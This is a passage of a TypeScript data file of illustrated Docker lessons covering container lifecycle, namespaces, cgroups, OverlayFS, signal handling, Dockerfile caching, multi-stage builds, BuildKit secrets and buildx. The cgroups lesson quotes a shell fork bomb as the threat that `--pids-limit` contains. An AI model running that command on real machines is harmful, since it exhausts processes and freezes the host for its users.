import { VisualStory } from '../types';

export const visualStories: Record<string, VisualStory> = {
  // ==================== CHAPTER 1: NAMESPACES, CGROUPS & INTERNALS ====================
  'container-lifecycle-cli': {
    title: 'The Waffle Blueprint (Image) vs 10 Hot Waffles (Containers) 🧇',
    emoji: '🧇',
    tagline: 'Why `docker run` creates a brand-new live instance every time — and how `exec`, `logs`, `ps`, `inspect` & `prune` rule Day 1.',
    storyScenario: 'Beginners often confuse an **Image** with a **Container**! Think of an Image (`postgres:17-alpine`) as a read-only **Class** or metal **Waffle Iron Blueprint** sitting in your pantry. Running `docker run` stamps out a live, running **Instance** (a hot Waffle / Container!). You can stamp 5 waffles from one blueprint, peek inside one with `docker exec -it`, read its diary with `docker logs`, check running ones with `docker ps`, and sweep stale leftovers with `docker system prune`.',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ DAY-1 CONFUSION: RUNNING 5 NEW CONTAINERS INSTEAD OF EXEC-ING INTO 1:
docker run postgres:17        # Starts container #1
docker run postgres:17 psql   # Starts a BRAND NEW empty container #2!
# Plus: stopped containers pile up until disk fills!`,
      description: 'Treating `docker run` like `docker exec` spawns duplicate isolated containers instead of entering an existing one, while forgotten exited containers clutter disk.'
    },
    theSolution: {
      codeSnippet: `# ✅ THE ESSENTIAL 6-COMMAND LIFECYCLE:
docker run -d --name api -p 3000:3000 my-api:1.0  # Create + start detached
docker ps -a                                     # List running & stopped
docker logs -f --tail 50 api                     # Stream stdout/stderr
docker exec -it api sh                           # Open shell inside running #1
docker inspect api                               # Full JSON config & IP/State
docker system prune -f                           # Clean stopped/unused junk`,
      description: 'Use `run` to spawn a new container from an image, `exec` to run commands inside an existing container, `logs`/`inspect` to observe it, and `prune` to reclaim space.'
    },
    visualSteps: [
      { label: 'Image = Blueprint / Class', sublabel: 'Immutable, read-only template', accent: 'cyan' },
      { label: 'docker run = New Instance', sublabel: 'Spawns live isolated container', accent: 'emerald' },
      { label: 'ps / logs / exec / inspect', sublabel: 'Observe & enter running container', accent: 'purple' },
      { label: 'stop / rm / prune', sublabel: 'Graceful shutdown & cleanup', accent: 'amber' }
    ],
    realLifeExamples: [
      { icon: '🧇', title: 'Blueprint vs Instance', desc: '1 Image (Class) can stamp out 100 running Containers (Objects) simultaneously.' },
      { icon: '🩺', title: 'docker exec -it', desc: 'Steps *inside* an already-running container without starting a second one.' },
      { icon: '📜', title: 'docker logs -f', desc: 'Follows live console output straight from `stdout`/`stderr`.' },
      { icon: '🧹', title: 'docker system prune', desc: 'Sweeps exited containers, dangling `<none>` images, and unused networks.' }
    ],
    teachingTakeaway: 'Image = read-only Class/Blueprint; Container = live running Instance. Master `run`, `ps`, `logs`, `exec`, `inspect`, and `prune` before diving into kernel internals.'
  },

  'containers-vs-vms': {
    title: 'The Apartment Building vs 10 Separate Houses 🏢',
    emoji: '🏢',
    tagline: 'Why containers boot in 200ms using your host Linux kernel instead of hauling 10 copies of Windows/Linux around.',
    storyScenario: 'A Virtual Machine is like building 10 completely separate houses, each with its own plumbing, electrical grid, and roof (Guest OS + Hypervisor), just to run 10 tiny Node apps — eating 16GB RAM before serving 1 request! A Container is an apartment building: all 10 tenants share ONE solid foundation (the Host Linux Kernel), while locked doors and meters (Namespaces + cgroups) keep them isolated so they boot in milliseconds!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ HAULING FULL VIRTUAL MACHINES FOR EVERY MICROSERVICE:
# 10 microservices × 2GB Guest OS RAM = 20GB wasted!
# Boot time: 45 seconds per scale-out event!`,
      description: 'Full VMs duplicate entire OS kernels and virtual hardware for every workload, wasting gigabytes of RAM and slowing autoscaling to a crawl.'
    },
    theSolution: {
      codeSnippet: `# ✅ OCI CONTAINERS (docker -> containerd -> runc -> Linux Kernel):
docker run --rm -d -p 3000:3000 my-api:1.0
# Boots in ~200ms! Just a regular isolated Linux process sharing the host kernel!`,
      description: 'Docker delegates to containerd and runc (OCI runtime) to configure kernel Namespaces and cgroups around your app process — zero Guest OS boot.'
    },
    visualSteps: [
      { label: 'Docker CLI / Daemon', sublabel: 'Pulls OCI image layers from registry', accent: 'cyan' },
      { label: 'containerd + runc', sublabel: 'Creates OCI bundle & spawns process', accent: 'purple' },
      { label: 'Linux Kernel Isolation', sublabel: 'Applies Namespaces + cgroups v2', accent: 'amber' },
      { label: '200ms Container Boot', sublabel: 'Near-native CPU & memory speed', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🏢', title: 'Apartment vs Detached Houses', desc: 'Shared plumbing/kernel, private locked apartments/namespaces.' },
      { icon: '📦', title: 'Shipping Container Standard (OCI)', desc: 'Same box runs identically on your Mac, GitHub Actions, and AWS EKS.' },
      { icon: '🪟', title: 'Mac/Windows Docker Desktop', desc: 'Containers are Linux processes — on macOS/Windows, Docker runs a tiny lightweight Linux VM under the hood!' },
      { icon: '⚡', title: 'Zero Hypervisor Tax', desc: 'No emulated BIOS or duplicate page caches.' }
    ],
    teachingTakeaway: 'A container is NOT a lightweight VM — it is a standard Linux process isolated by kernel Namespaces, metered by cgroups, and packaged as an OCI filesystem.'
  },

  'linux-namespaces': {
    title: 'The Horse Blinders & Fake IDs of the Linux Kernel 🕶️',
    emoji: '🕶️',
    tagline: 'How `ps aux` inside a container thinks it is PID 1 on a brand-new machine when it’s actually PID 48219 on the host.',
    storyScenario: 'How does one Linux kernel convince a container that it owns the entire computer? It puts VR blinders called **Namespaces** on the process! `PID` namespace makes your app think it is PID 1. `NET` namespace gives it its own `eth0` and `localhost`. `MNT` gives it its own `/` root folder. `UTS` gives it its own hostname. Meanwhile, on the host machine (`ps aux`), you can see the container’s real PID walking around in plain sight!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ RUNNING PROCESSES DIRECTLY ON ONE SHARED HOST:
# App A sees App B's processes, binds the same port 3000,
# and overwrites /etc/nginx/nginx.conf for everyone!`,
      description: 'Without namespaces, processes share one global PID table, one network stack, and one filesystem, causing port conflicts and zero isolation.'
    },
    theSolution: {
      codeSnippet: `# ✅ KERNEL NAMESPACE ISOLATION (clone / unshare):
# PID  -> Container sees only its own PID 1..N
# NET  -> Private eth0, routing table & loopback localhost
# MNT  -> Private rootfs (OverlayFS)
# IPC  -> Isolated shared memory segments
# UTS  -> Private container hostname
# USER -> Root UID 0 inside maps to unprivileged UID 100000 outside!`,
      description: 'Linux namespaces scope kernel resources per container so each service gets private processes, ports, mounts, and hostnames.'
    },
    visualSteps: [
      { label: 'PID Namespace', sublabel: 'Hides host & sibling processes', accent: 'cyan' },
      { label: 'NET Namespace', sublabel: 'Private IP, ports & loopback lo', accent: 'purple' },
      { label: 'MNT + UTS', sublabel: 'Private / filesystem & hostname', accent: 'amber' },
      { label: 'USER Namespace', sublabel: 'Maps UID 0 inside -> unprivileged outside', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🕶️', title: 'Horse Blinders', desc: 'The container can only see straight ahead inside its own room.' },
      { icon: '🏨', title: 'Hotel Room Numbers', desc: 'Every guest has a "Kitchen" and "Door 1" inside their suite, isolated from Suite 402.' },
      { icon: '🔍', title: 'Host Transparency', desc: 'Run `ps aux` on the Linux host and you’ll see your container’s Node/Python process directly!' },
      { icon: '🎭', title: 'USER Namespace', desc: 'Letting a process think it is UID 0 (root) inside while having zero root power on the host.' }
    ],
    teachingTakeaway: 'Namespaces control what a container can **SEE** (PIDs, network interfaces, mounts, hostnames, users).'
  },

  'cgroups-v2-limits': {
    title: 'The Greedy Roommate & The Circuit Breaker Meter (cgroups v2) ⚡',
    emoji: '⚡',
    tagline: 'Why one memory-leaking container shouldn’t OOM-kill your entire production Kubernetes node (Exit Code 137!).',
    storyScenario: 'Namespaces give each roommate a private bedroom, but if Roommate A cranks 12 space heaters, the whole house’s breaker trips! **Control Groups (cgroups v2)** put a hard electricity & water meter on each container: `--memory=512m` and `--cpus=1.5`. If one buggy container leaks 600MB of RAM, the kernel’s cgroup OOM-killer snipes ONLY that container (`Exit Code 137 = 128 + SIGKILL 9`) while neighbors stay 100% healthy!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ UNLIMITED CONTAINER RESOURCE BOMBS:
docker run -d leaky-analytics-app
# Leaks 32GB RAM -> Linux kernel OOM-kills Postgres & Redis on the same host!`,
      description: 'Without memory/CPU limits, a single runaway container starves neighboring services and triggers host-wide OOM crashes.'
    },
    theSolution: {
      codeSnippet: `# ✅ HARD CGROUPS v2 RESOURCE GUARDRAILS:
docker run -d \\
  --memory=512m --memory-swap=512m \\
  --cpus=1.5 \\
  --pids-limit=256 \\
  my-api:1.0
# Note: Exit Code 137 = OOMKilled by cgroup limit!`,
      description: 'cgroups v2 enforce strict memory ceilings, CPU CFS quotas, and `--pids-limit` (stopping fork bombs) per container.'
    },
    visualSteps: [
      { label: 'Namespaces = Visibility', sublabel: 'What a container can see', accent: 'cyan' },
      { label: 'cgroups = Quotas', sublabel: 'How much RAM, CPU & PIDs it can use', accent: 'purple' },
      { label: 'Memory > --memory?', sublabel: 'Kernel OOM-kills ONLY that container', accent: 'rose' },
      { label: 'Exit Code 137 Alert', sublabel: '128 + 9 (SIGKILL) = OOMKilled!', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '⚡', title: 'Apartment Breaker Box', desc: 'Overloading Room 3 trips Room 3’s breaker — not the entire city block.' },
      { icon: '💣', title: 'Fork Bomb Shield (--pids-limit)', desc: 'Caps max spawned threads/processes so `:(){ :|:& };:` can’t freeze the host!' },
      { icon: '🚨', title: 'Exit 137 Clue', desc: 'Saw `Exit Code 137` in `docker ps -a`? Your container hit `--memory` (OOMKilled) or got `SIGKILL`ed!' },
      { icon: '🧠', title: 'JVM / Node Memory Aware', desc: 'Modern Node (`--max-old-space-size`) & JVM (`UseContainerSupport`) read cgroup v2 limits automatically.' }
    ],
    teachingTakeaway: 'Namespaces control what a container can SEE; cgroups control how much RAM, CPU, I/O, and PIDs it can USE.'
  },

  'overlayfs-copy-on-write': {
    title: 'The Transparent Acetate Sheets (OverlayFS) 🥞',
    emoji: '🥞',
    tagline: 'How 50 running containers share ONE 200MB base image on disk without copying 10GB of files.',
    storyScenario: 'If you spin up 50 identical containers from a 200MB image, does Docker copy 10GB onto your SSD? Nope! Docker stacks read-only image layers like transparent overhead projector sheets (**OverlayFS `lowerdir`**), and puts ONE thin writable scratchpad sheet (**`upperdir`**) on top for each container! Reading a file reads straight through the stack; editing a file triggers **Copy-on-Write** — copying only that one file up to the container’s writable top layer!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ WRITING HUGE LOGS / DB FILES INTO CONTAINER WRITABLE LAYER:
docker run my-app > /var/log/huge.log # Bloats OverlayFS upperdir!
# When container stops/removes -> writable upperdir vanishes forever!`,
      description: 'Writing heavy logs or persistent data into the ephemeral Copy-on-Write upperdir hurts I/O speed and loses all data when the container is replaced.'
    },
    theSolution: {
      codeSnippet: `# ✅ READ-ONLY IMAGE LAYERS + VOLUMES FOR WRITES:
# 50 containers share ONE read-only lowerdir (0 extra disk!).
# Mount a Docker Volume for persistent/heavy writes (bypasses OverlayFS CoW!):
docker run -v pgdata:/var/lib/postgresql/data postgres:17`,
      description: 'OverlayFS shares immutable lower image layers across all containers; mount Volumes or `tmpfs` for database writes and scratch files.'
    },
    visualSteps: [
      { label: 'Immutable lowerdir(s)', sublabel: 'Shared read-only image layers', accent: 'cyan' },
      { label: 'Thin upperdir', sublabel: 'Per-container ephemeral scratch layer', accent: 'purple' },
      { label: 'Copy-on-Write (CoW)', sublabel: 'Edits copy file up before modifying', accent: 'amber' },
      { label: 'merged Unified View', sublabel: 'Container sees one seamless / filesystem', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '📽️', title: 'Overhead Transparency Stack', desc: 'Base map stays untouched; you draw red circles on a clear sheet laid on top.' },
      { icon: '🤍', title: 'Whiteout Files (.wh.*)', desc: 'Deleting a base-image file creates a tiny "whiteout" marker in `upperdir` hiding the lower file!' },
      { icon: '💾', title: 'Why Volumes Win for DBs', desc: 'Copy-on-Write slows heavy random writes; Volumes write straight to native host storage.' },
      { icon: '🧹', title: 'docker system df', desc: 'Inspect how much shared image vs writable container space is actually used.' }
    ],
    teachingTakeaway: 'Image layers are read-only and shared via OverlayFS; container writes go to an ephemeral Copy-on-Write `upperdir` — always use Volumes for persistent or heavy I/O.'
  },

  'pid1-signals-graceful-stop': {
    title: 'The PID 1 Zombie Trap & The 10-Second `SIGKILL` Executioner 🧟',
    emoji: '🧟',
    tagline: 'Why `docker stop` hangs for 10 seconds and brutally kills your in-flight requests if you run `CMD npm start`.',
    storyScenario: 'On normal Linux, PID 1 (`systemd`/`init`) handles two special jobs: forwarding `SIGTERM` shutdown signals and reaping orphan zombie child processes. Inside a container, YOUR app becomes PID 1! Worse, if you write `CMD npm start` (shell form `/bin/sh -c`), `/bin/sh` steals PID 1 and IGNORES `SIGTERM`! `docker stop` waits 10 impatient seconds, shrugs, and blasts `SIGKILL` (Exit 137), dropping active user requests!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ SHELL-FORM / NPM WRAPPER PID 1 TRAP:
CMD npm start
# /bin/sh runs as PID 1 -> ignores SIGTERM -> docker stop hangs 10s -> SIGKILL!`,
      description: 'Shell wrappers and `npm` swallow `SIGTERM`, preventing graceful HTTP/DB shutdown and causing 10-second deploy delays + dropped traffic.'
    },
    theSolution: {
      codeSnippet: `# ✅ EXEC FORM + INIT / TINI + GRACEFUL SIGTERM HANDLER:
FROM node:22-alpine
RUN apk add --no-cache tini
ENTRYPOINT ["/sbin/tini", "--"]
CMD ["node", "server.js"]
# Or: docker run --init ... (forwards signals & reaps zombies!)`,
      description: 'Always use JSON exec form (`["node", "server.js"]`), wrap with `tini` / `--init` if spawning child processes, and handle `SIGTERM` cleanly.'
    },
    visualSteps: [
      { label: 'docker stop Sent', sublabel: 'Sends SIGTERM to container PID 1', accent: 'cyan' },
      { label: 'Shell Form Trap?', sublabel: '/bin/sh ignores SIGTERM -> 10s hang!', accent: 'rose' },
      { label: 'Exec Form + tini', sublabel: 'Forwards SIGTERM & reaps zombies', accent: 'purple' },
      { label: 'Clean Exit 0', sublabel: 'Drains HTTP & closes DB in <500ms', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🚪', title: 'Deaf Security Guard', desc: 'Using `CMD npm start` puts a guard at PID 1 who refuses to pass the "Closing Time" (`SIGTERM`) message to your app.' },
      { icon: '🧟', title: 'Zombie Process Reaping', desc: 'If your app spawns subprocesses (like FFmpeg/Chrome), `tini` adopts and reaps dead children so PIDs don’t leak.' },
      { icon: '⏱️', title: 'Always 10s Slow Stops?', desc: 'If every `docker stop` or K8s pod termination takes exactly 10s/30s, you have a PID 1 signal bug!' },
      { icon: '👋', title: 'Graceful Drain', desc: 'On `SIGTERM`, stop accepting new connections, finish active ones, close Postgres pool, exit(0).' }
    ],
    teachingTakeaway: 'Never use shell-form `CMD` or `npm start` as PID 1 in production. Use JSON exec form (`["node", "server.js"]`) with `tini` (or `--init`) and handle `SIGTERM`.'
  },

  // ==================== CHAPTER 2: LAYER CACHING, MULTI-STAGE & DISTROLESS ====================
  'dockerfile-layer-cache': {
    title: 'The `COPY . .` Cache Murderer & The 12-Minute CI Build 🐢',
    emoji: '🐢',
    tagline: 'Why changing ONE comment in `README.md` forced your CI pipeline to re-download 1,400 npm packages.',
    storyScenario: 'Docker builds images layer by layer, caching each instruction. The moment ONE layer changes, Docker invalidates and rebuilds EVERY single layer below it! Putting `COPY . .` BEFORE `RUN npm ci` means changing a single typo in `src/App.tsx` busts the cache for `COPY . .`, forcing `npm ci` to re-download the entire internet on every commit. Flip the order: copy `package*.json` FIRST, install dependencies, and copy source code LAST!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ CACHE BUSTING ON EVERY CODE EDIT:
FROM node:22
WORKDIR /app
COPY . .         # Any 1-line edit in src/ busts cache right here!
RUN npm ci       # Re-downloads 400MB from npm on EVERY build!`,
      description: 'Copying the entire repo before installing dependencies invalidates dependency caching on every code or README change.'
    },
    theSolution: {
      codeSnippet: `# ✅ CACHE-OPTIMIZED LAYER ORDER + .dockerignore:
FROM node:22-slim
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --omit=dev   # Cached unless lockfile changes!
COPY src ./src          # Fast 50ms layer at the very bottom!`,
      description: 'Order Dockerfile instructions from least-frequently changed (OS, dependency lockfiles) to most-frequently changed (app source), backed by `.dockerignore`.'
    },
    visualSteps: [
      { label: '1. Base OS & Tools', sublabel: 'Changes monthly (CACHED)', accent: 'cyan' },
      { label: '2. Lockfile + Install', sublabel: 'Changes weekly (CACHED)', accent: 'purple' },
      { label: '3. App Source Code', sublabel: 'Changes hourly (Fast copy)', accent: 'amber' },
      { label: '.dockerignore Shield', sublabel: 'Excludes .git, node_modules & .env!', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🧱', title: 'Jenga Tower Rules', desc: 'If you swap the bottom brick (`COPY . .`), every brick stacked above it (`RUN npm ci`) must be rebuilt!' },
      { icon: '🛡️', title: '.dockerignore Secret Shield', desc: 'Without `.dockerignore`, `COPY . .` uploads your 500MB `node_modules`, `.git/` history, and `.env` secrets to the Docker daemon!' },
      { icon: '⚡', title: '12m ➔ 8s Builds', desc: 'Fixing layer order alone routinely cuts CI Docker build times by 90%.' },
      { icon: '🔗', title: 'Combine apt-get + rm', desc: 'Run `apt-get update && apt-get install -y ... && rm -rf /var/lib/apt/lists/*` in ONE `RUN` so temp lists don’t stay baked in an earlier layer!' }
    ],
    teachingTakeaway: 'Order Dockerfile steps from least-changed to most-changed, always include a `.dockerignore`, and clean up apt/apk caches in the same `RUN` layer.'
  },

  'multistage-distroless': {
    title: 'Shrinking a 1.2GB Fat Image to an 18MB Distroless Ninja 🥷',
    emoji: '🥷',
    tagline: 'Why shipping `gcc`, `tsc`, and `curl` into production gives hackers free tools and slows deploys.',
    storyScenario: 'Imagine baking a birthday cake and shipping the entire oven, flour mill, and mixing bowls inside the delivery box! Single-stage Dockerfiles ship compilers (`gcc`, `typescript`, `go`, `maven`) and devDependencies straight into production — bloating images to 1.2GB and packing dozens of OS CVEs. Multi-stage builds compile in a `builder` stage, then copy ONLY the compiled binary/dist into a tiny `distroless` or `scratch` runtime stage!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ 1.2GB BLOATED SINGLE-STAGE IMAGE:
FROM node:22
COPY . .
RUN npm install && npm run build
# Ships TypeScript compiler, devDeps, curl, bash, git & 400 OS CVEs to prod!`,
      description: 'Single-stage images bundle build tools and devDependencies into production, multiplying image pull times and attack surface.'
    },
    theSolution: {
      codeSnippet: `# ✅ TWO-STAGE MULTI-STAGE BUILD -> TINY RUNTIME:
FROM node:22-slim AS builder
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
RUN npm run build

FROM gcr.io/distroless/nodejs22-debian12 AS runner
WORKDIR /app
COPY --from=builder /app/dist ./dist
COPY --from=builder /app/node_modules ./node_modules
CMD ["dist/server.js"]`,
      description: 'Multi-stage builds discard compilers and devDependencies completely; Distroless removes shells (`sh`/`bash`) and package managers (`apt`) for minimal CVEs.'
    },
    visualSteps: [
      { label: 'Stage 1: Builder', sublabel: 'Compiles TS / Go / Rust / Java', accent: 'cyan' },
      { label: 'Discard Build Tools', sublabel: 'Compilers & devDeps left behind', accent: 'purple' },
      { label: 'Stage 2: Distroless/Alpine', sublabel: 'COPY --from=builder artifact only', accent: 'amber' },
      { label: 'Tiny + Fewer CVEs', sublabel: '1.2GB ➔ 50MB, zero bash shell!', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🎂', title: 'Ship the Cake, Not the Oven', desc: 'Bake in `AS builder`, deliver only the finished cake in `AS runner`.' },
      { icon: '🥷', title: 'Distroless = No Shell', desc: 'If an attacker gets RCE in Distroless, there isn’t even `/bin/sh` or `curl` inside to run scripts!' },
      { icon: '🏔️', title: 'Alpine musl Caveat', desc: 'Alpine (`musl libc`) is tiny, but Python wheels or native C++ addons compiled for `glibc` can break or run slower on `musl` — `debian-slim` or `distroless` avoids that!' },
      { icon: '🚀', title: 'Scratch for Go/Rust', desc: 'Static Go/Rust binaries run on `FROM scratch` (0MB base OS) — literally just your binary!' }
    ],
    teachingTakeaway: 'Always use Multi-Stage builds in production to leave compilers behind, and prefer `distroless`, `scratch` (Go/Rust), or `bookworm-slim` over full fat base images.'
  },

  'buildkit-cache-secrets': {
    title: 'BuildKit Secret Mounts & `--mount=type=cache` Superpowers ⚡',
    emoji: '⚡',
    tagline: 'Why `ARG NPM_TOKEN` leaks your secret forever in `docker history`, and how BuildKit keeps secrets out of layers.',
    storyScenario: 'Suppose you pass a private npm/GitHub token via `ARG NPM_TOKEN` so `RUN npm ci` can fetch private packages. Disaster! That token is permanently baked into the image’s build metadata (`docker history`) for anyone who pulls the image! Modern **BuildKit** gives you `--mount=type=secret` (mounts the secret temporarily during `RUN` ONLY, leaving ZERO trace in the final image) and `--mount=type=cache` (persists `~/.npm` or `/root/.cache/pip` across builds)!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ BAKING SECRETS INTO IMAGE HISTORY FOREVER:
ARG GITHUB_TOKEN
RUN echo "//npm.pkg.github.com/:_authToken=\${GITHUB_TOKEN}" > .npmrc && npm ci
# Anyone running 'docker history' or inspecting layers steals GITHUB_TOKEN!`,
      description: 'Passing tokens via `ARG` or `ENV` or writing `.npmrc` inside a `RUN` layer permanently exposes credentials inside image metadata/layers.'
    },
    theSolution: {
      codeSnippet: `# ✅ BUILDKIT SECRET MOUNT + PERSISTENT CACHE MOUNT:
# syntax=docker/dockerfile:1
RUN --mount=type=cache,target=/root/.npm \\
    --mount=type=secret,id=npmrc,target=/root/.npmrc \\
    npm ci --omit=dev
# Build with: docker build --secret id=npmrc,src=$HOME/.npmrc .`,
      description: 'BuildKit `--mount=type=secret` injects credentials in-memory only for that `RUN` step (zero layer trace), while `--mount=type=cache` speeds up package installs 5x.'
    },
    visualSteps: [
      { label: '# syntax=docker/dockerfile:1', sublabel: 'Enables modern BuildKit parser', accent: 'cyan' },
      { label: '--mount=type=secret', sublabel: 'Injected for 1 RUN, never saved to layer', accent: 'rose' },
      { label: '--mount=type=cache', sublabel: 'Persists npm/pip/cargo/maven cache', accent: 'purple' },
      { label: 'Clean Zero-Secret Image', sublabel: 'docker history reveals zero tokens', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🕶️', title: 'Disappearing Ink Pass', desc: '`--mount=type=secret` lets `npm` read the token during install, then vanishes before the layer snapshots.' },
      { icon: '🗄️', title: 'Persistent Tool Cache', desc: '`--mount=type=cache` keeps downloaded tarballs between builds even when `package-lock.json` changes!' },
      { icon: '🚨', title: 'Delete in Next RUN? Too Late!', desc: 'Running `rm .npmrc` in a *later* `RUN` instruction does NOT erase it from the previous immutable OverlayFS layer!' },
      { icon: '⚡', title: 'Parallel Stage Graph', desc: 'BuildKit executes independent multi-stage targets concurrently automatically.' }
    ],
    teachingTakeaway: 'Never use `ARG` or `ENV` for build-time secrets — use BuildKit `--mount=type=secret` and accelerate dependency installs with `--mount=type=cache`.'
  },

  'cmd-entrypoint-shell-exec': {
    title: '`CMD` vs `ENTRYPOINT` & The Shell-Form Trap 🎭',
    emoji: '🎭',
    tagline: 'Combining fixed binary `ENTRYPOINT` with default overrideable `CMD` flags — and always using JSON brackets.',
    storyScenario: 'Beginners confuse `CMD` and `ENTRYPOINT` constantly. Think of `ENTRYPOINT` as the **fixed tool** you are building (e.g. `["curl"]`), and `CMD` as the **default arguments** (`["--help"]`) that users can easily override on `docker run`! And ALWAYS write both in JSON Exec Form (`["node", "app.js"]`), never Shell Form (`node app.js`), because Shell Form wraps your command in `/bin/sh -c` and breaks `SIGTERM`!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ SHELL FORM + OVERWRITING EVERYTHING:
ENTRYPOINT node server.js   # Runs /bin/sh -c "node server.js" -> breaks SIGTERM!
CMD --port 8080             # Shell form ignores CMD args completely!`,
      description: 'Shell-form `ENTRYPOINT` ignores `CMD` arguments and runs `/bin/sh` as PID 1, breaking graceful shutdown.'
    },
    theSolution: {
      codeSnippet: `# ✅ EXEC FORM ENTRYPOINT + OVERRIDEABLE CMD DEFAULTS:
ENTRYPOINT ["python", "-m", "uvicorn", "app.main:app"]
CMD ["--host", "0.0.0.0", "--port", "8000"]

# Default: runs uvicorn --host 0.0.0.0 --port 8000
# Override: docker run my-api --port 9000 -> appends cleanly!`,
      description: 'Using JSON exec form for both `ENTRYPOINT` and `CMD` concatenates them cleanly without a shell wrapper and preserves PID 1 signals.'
    },
    visualSteps: [
      { label: 'ENTRYPOINT = Fixed Binary', sublabel: 'Always runs (unless --entrypoint)', accent: 'cyan' },
      { label: 'CMD = Default Args/Cmd', sublabel: 'Replaced by args after image name', accent: 'purple' },
      { label: 'JSON Exec Form ["a","b"]', sublabel: 'Direct execve(), no /bin/sh wrapper', accent: 'amber' },
      { label: 'Clean CLI Container', sublabel: 'docker run myimg --flag works!', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🔧', title: 'Power Drill + Bit', desc: '`ENTRYPOINT` is the drill; `CMD` is the default Phillips bit you can swap via `docker run` args.' },
      { icon: '🐚', title: 'When Do You Need `sh -c`?', desc: 'Only when expanding `$PORT` env vars in `CMD` — and even then, use `exec node server.js` so `node` replaces `/bin/sh` as PID 1!' },
      { icon: '📜', title: 'Docker Entrypoint Script', desc: 'If using `docker-entrypoint.sh`, end it with `exec "$@"` so your app takes over PID 1!' },
      { icon: '✅', title: 'Golden Rule', desc: 'JSON brackets `["..."]` for `ENTRYPOINT` and `CMD` unless you intentionally need shell expansion.' }
    ],
    teachingTakeaway: 'Use `ENTRYPOINT` for the fixed executable and `CMD` for overridable default arguments — always in JSON exec form (`["bin", "arg"]`), or `exec "$@"` in wrapper scripts.'
  },

  'oci-multiarch-buildx': {
    title: 'Multi-Arch `buildx`, GHCR Registry Auth & Remote CI Caching 🌍',
    emoji: '🌍',
    tagline: 'Shipping `amd64` + `arm64` to Docker Hub / GHCR with immutable Git SHA tags and `--cache-from` CI speed.',
    storyScenario: 'You build a crisp container on your Apple Silicon Mac (`linux/arm64`), push it to GHCR/Docker Hub, and deploy to an Intel server (`linux/amd64`). Boom: `exec format error`! With **Docker Buildx**, one build publishes BOTH architectures under a single **OCI Image Index**, tags releases immutably (`v1.4.2` + `sha-8f3c1a2`, NEVER `:latest` in prod!), authenticates cleanly to GHCR, and uses `--cache-from=type=gha` / `--cache-to=type=registry` so GitHub Actions finishes in 20 seconds instead of 8 minutes!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ ARM64 MAC BUILD -> AMD64 PROD CRASH + SLOW UN-CACHED CI:
docker build -t myorg/api:latest . && docker push myorg/api:latest
# 1. On x86 EC2: exec user process caused: exec format error!
# 2. :latest overwrites prod history silently!
# 3. Fresh CI runners have 0 local cache -> rebuilds everything from scratch!`,
      description: 'Single-arch `:latest` builds break across CPU architectures, hide which commit is deployed, and waste minutes in ephemeral CI runners without remote cache.'
    },
    theSolution: {
      codeSnippet: `# ✅ MULTI-ARCH + GHCR AUTH + IMMUTABLE SHA TAG + REMOTE CACHE:
echo "$GITHUB_TOKEN" | docker login ghcr.io -u "$USER" --password-stdin
docker buildx build \\
  --platform linux/amd64,linux/arm64 \\
  --cache-from type=gha --cache-to type=gha,mode=max \\
  --sbom=true --provenance=true \\
  -t ghcr.io/edxpro/api:sha-8f3c1a2 -t ghcr.io/edxpro/api:1.4.2 --push .`,
      description: '`docker buildx` publishes multi-arch OCI manifests to GHCR/Docker Hub with immutable SemVer + Git SHA tags and remote CI layer caching.'
    },
    visualSteps: [
      { label: 'Auth to GHCR / Hub', sublabel: 'docker login ghcr.io --password-stdin', accent: 'cyan' },
      { label: 'Remote CI Cache', sublabel: '--cache-from / --cache-to type=gha', accent: 'purple' },
      { label: 'Multi-Arch OCI Index', sublabel: 'linux/amd64 + linux/arm64 + SBOM', accent: 'amber' },
      { label: 'SemVer + Git SHA Tags', sublabel: 'Never deploy :latest in production!', accent: 'emerald' }
    ],
    realLifeExamples: [
      { icon: '🔌', title: 'Universal Travel Adapter', desc: 'One image tag serves native silicon on Mac M4, AWS Graviton, and Intel servers.' },
      { icon: '🏷️', title: 'Git SHA + SemVer Tags', desc: 'Deploying `:sha-8f3c1a2` tells you the exact git commit running in prod and makes rollbacks trivial.' },
      { icon: '⚡', title: 'Remote Registry Cache', desc: 'Ephemeral GitHub Actions VMs pull cached layers from `type=gha` or `type=registry` in seconds.' },
      { icon: '🧾', title: 'SBOM (--sbom=true)', desc: 'Attaches a machine-readable ingredient list right inside the registry.' }
    ],
    teachingTakeaway: 'Publish multi-arch OCI manifests with `buildx`, tag with SemVer + Git SHA (never `:latest`), and enable `--cache-from`/`--cache-to` in CI/CD.'
  },

  // ==================== CHAPTER 3: CONTAINER NETWORKING & VOLUMES ====================
  'bridge-veth-dns': {
    title: 'The Virtual Patch Cable (`veth`) & Embedded Docker DNS 🔌',
    emoji: '🔌',
    tagline: 'Why `ping postgres` FAILS on the default `bridge` network, yet works magically on a user-defined bridge.',
    storyScenario: 'Each container lives in its own isolated `NET` namespace with a private `eth0`. How does it reach other containers or the internet? Docker plugs a virtual Ethernet patch cable (**`veth` pair**) from the container’s `eth0` straight into a virtual Linux switch (**Bridge**)! Here’s the #1 beginner trap: the legacy default `bridge` does NOT provide automatic DNS by container name! Creating a **user-defined bridge** (`docker network create app-net`) activates Docker’s embedded DNS at `127.0.0.11`, so `postgres:5432` resolves instantly!',
    theProblemWithoutIt: {
      codeSnippet: `# ❌ USING LEGACY DEFAULT BRIDGE NETWORK:
docker run -d --name db postgres:17
docker run -d --name api my-api
